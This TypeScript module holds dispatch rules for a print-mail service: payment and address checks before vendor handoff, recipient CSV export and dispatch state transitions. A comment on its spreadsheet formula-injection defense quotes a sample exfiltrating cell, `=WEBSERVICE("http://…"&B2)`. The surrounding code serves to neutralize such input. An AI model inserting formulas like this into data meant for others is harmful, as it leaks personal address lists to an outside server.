// Pure fulfillment logic — no IO, no Supabase, no Stripe. Everything here is
// decision-making the dispatch service (dispatch-service.ts) applies.

import { extractTokens } from '../../components/designer/tokens/token-engine'
import type { PrintProduct } from '@/lib/orders/production-check'

// Redstone's notes field is bounded. A variant must not silently lose its
// stock or finish selection on either handoff channel.
export function confirmedInstructions(product: PrintProduct, products: readonly PrintProduct[]): boolean {
  const text = product.printerInstructions
  if (!text?.trim() || (product.channel === 'redstone' && text.length > 500)) return false
  return !products.some(other => other.vendor === product.vendor && other.channel === product.channel &&
    (other.stock !== product.stock || other.finish !== product.finish) &&
    other.printerInstructions?.trim() === text.trim())
}

export function isOrderProof(stored: string | null, owner: string | null | undefined, orderId: string): boolean {
  if (!stored || !owner || !orderId) return false
  const path = stored.replace(/^https?:\/\/[^/]+\/storage\/v1\/object\/(public|sign)\/design-previews\//i, '').split('?')[0]
  const prefix = `${owner}/proofs/order-${orderId}`
  return path === prefix + '.pdf' || (path.startsWith(prefix) && /^-[a-f0-9]{64}\.pdf$/.test(path.slice(prefix.length)))
}

// The vendor receives a flat PDF. A CSV cannot restore its substituted tokens.
export function hasRecipientFields(state: Record<string, unknown> | undefined): boolean {
  const content = state?.designAndContent as { design?: unknown } | undefined
  const design = (content?.design ?? state?.design) as { designJson?: unknown } | undefined
  const fields = extractTokens(JSON.stringify(design?.designJson ?? {}))
  return fields.some(field => !field.startsWith('sender_'))
}

export interface DispatchableOrder {
  id: string
  status: string
  payment_status: string | null
  mail_class?: string | null
  stripe_payment_intent_id?: string | null
  record_count?: number | null
  proof_urls?: unknown
  metadata?: { order_state?: Record<string, unknown> } | null
}

export type DispatchGuard = { ok: true } | { ok: false; reason: string }

/**
 * May this order be handed to a vendor?
 *
 * Two hard rules: the order must have reached production ('processing', which
 * is what proof-approval + capture sets), and the money must actually be
 * captured. Never send work to a printer that hasn't been paid for.
 */
export function canDispatch(order: DispatchableOrder, auto = false): DispatchGuard {
  if (order.status !== 'processing') {
    return {
      ok: false,
      reason: `Order is '${order.status}' — only captured orders in 'processing' can be dispatched`,
    }
  }
  if (order.payment_status !== 'captured') {
    return {
      ok: false,
      reason: `Payment is '${order.payment_status ?? 'missing'}', not captured — refusing to dispatch unpaid work`,
    }
  }
  const state = order.metadata?.order_state
  if ((state?.payment as { livemode?: boolean } | undefined)?.livemode === false) {
    return { ok: false, reason: 'Test payments cannot be sent to a print vendor.' }
  }
  const validation = state?.accuzipValidation as { validationMode?: string } | undefined
  if (
    validation?.validationMode === 'skipped_dev' ||
    (state && 'fulfillmentRecipients' in state && validation?.validationMode !== 'live')
  ) {
    return { ok: false, reason: 'Refusing to dispatch an order without verified addresses' }
  }
  if ((order.record_count ?? 0) > 1 && hasRecipientFields(state)) {
    return { ok: false, reason: 'Refusing to dispatch a sample proof. Prepare artwork for each recipient.' }
  }
  if (auto && order.mail_class !== 'full_service') {
    return { ok: false, reason: 'This service level requires a manual handoff' }
  }
  return { ok: true }
}

/** Column contract handed to print vendors. Order is part of the contract. */
const CSV_COLUMNS = [
  'Record_ID',
  'First_Name',
  'Last_Name',
  'Address_1',
  'Address_2',
  'City',
  'State',
  'Zip_Code',
  'Company',
] as const

const FIELD_KEYS = [
  'first_name',
  'last_name',
  'address_line_1',
  'address_line_2',
  'city',
  'state',
  'zip_code',
  'company',
] as const

/**
 * Excel, LibreOffice and Sheets execute any cell whose first character is one
 * of these. Recipient fields are customer-supplied (CSV import or manual entry)
 * and vendors open recipients.csv in a spreadsheet, so an unescaped
 * `=WEBSERVICE("http://…"&B2)` in a first_name would run on their machine and
 * exfiltrate the rest of the list. Prefixing an apostrophe makes the cell text
 * without losing a character of the original value (CWE-1236).
 */
const FORMULA_PREFIX = /^(?:[\s\p{Default_Ignorable_Code_Point}]*[=+\-@]|[\t\r\n])/u

export function neutralizeSpreadsheetFormula(value: string): string {
  return FORMULA_PREFIX.test(value) ? `'${value}` : value
}

// A defensive quote in a spreadsheet may become a literal mark on a mailpiece.
// Stop production if any approved field would require such a conversion.
export function recipientCellsSupported(records: Record<string, unknown>[]): boolean {
  return records.every(record => FIELD_KEYS.every(key => {
    const value = record[key]
    if (value == null) return true
    if (typeof value !== 'string' || /[\uFFFD\p{Cc}\p{Cs}\p{Zl}\p{Zp}\p{Bidi_Control}]/u.test(value)) return false
    return !FORMULA_PREFIX.test(value.normalize('NFKC'))
  }))
}

function csvCell(value: unknown): string {
  const s = neutralizeSpreadsheetFormula(value == null ? '' : String(value))
  return /[",\n\r]/.test(s) ? `"${s.replace(/"/g, '""')}"` : s
}

/**
 * Recipient CSV for the vendor. Record_ID is a 1-based sequence number so the
 * vendor can reference specific pieces back to us in proofs and returns.
 */
export function buildRecipientCsv(records: Record<string, unknown>[]): string {
  const rows = records.map((record, i) =>
    [i + 1, ...FIELD_KEYS.map((k) => record[k])].map(csvCell).join(',')
  )
  return [CSV_COLUMNS.join(','), ...rows].join('\n') + '\n'
}

/** Pull a usable send-to address out of the vendor's contact_info jsonb. */
export function vendorContactEmail(contactInfo: unknown): string | null {
  if (!contactInfo || typeof contactInfo !== 'object') return null
  const email = (contactInfo as Record<string, unknown>).email
  if (typeof email !== 'string') return null
  return email.includes('@') ? email : null
}

export type DispatchTransition =
  | 'accepted'
  | 'in_production'
  | 'shipped'
  | 'delivered'
  | 'failed'

/** Dispatch lifecycle order. Forward-only (skipping ahead is allowed). */
const STAGE_ORDER: Record<string, number> = {
  sent: 0,
  accepted: 1,
  in_production: 2,
  shipped: 3,
  delivered: 4,
}

/** Which dispatch stages move the customer-facing order status. */
const ORDER_STATUS_FOR: Partial<Record<DispatchTransition, 'shipped' | 'completed'>> = {
  shipped: 'shipped',
  delivered: 'completed',
}

export type TransitionResult =
  | { ok: true; orderStatus: 'shipped' | 'completed' | null }
  | { ok: false; reason: string }

/** An interrupted send needs manual confirmation with the vendor before retry. */
export function canReconcileDispatch(dispatchedAt: unknown, now = Date.now()): boolean {
  return typeof dispatchedAt === 'string' && now - Date.parse(dispatchedAt) >= 15 * 60 * 1000
}

/**
 * Validate a dispatch status change and report whether the order status should
 * move with it. A late rejection cannot reverse a shipment or open a retry.
 */
export function applyDispatchTransition(
  current: string,
  next: DispatchTransition,
  reconcile = false
): TransitionResult {
  if (current === 'sending') {
    if (reconcile && (next === 'failed' || next === 'accepted')) {
      return { ok: true, orderStatus: null }
    }
    return { ok: false, reason: 'Cannot move a pending dispatch before manual verification' }
  }
  if (!Object.hasOwn(STAGE_ORDER, current)) {
    return { ok: false, reason: 'Unknown dispatch state' }
  }
  if (next === 'failed') {
    return STAGE_ORDER[current] < STAGE_ORDER.shipped
      ? { ok: true, orderStatus: null }
      : { ok: false, reason: 'Cannot move a mailed order to failed' }
  }

  const from = STAGE_ORDER[current]
  const to = STAGE_ORDER[next]

  if (!Object.hasOwn(STAGE_ORDER, next) || (next === 'delivered' && current !== 'shipped')) {
    return { ok: false, reason: 'Cannot move to this status before confirming shipment' }
  }
  if (to <= from) {
    return { ok: false, reason: `Cannot move dispatch from '${current}' back to '${next}'` }
  }

  return { ok: true, orderStatus: ORDER_STATUS_FOR[next] ?? null }
}
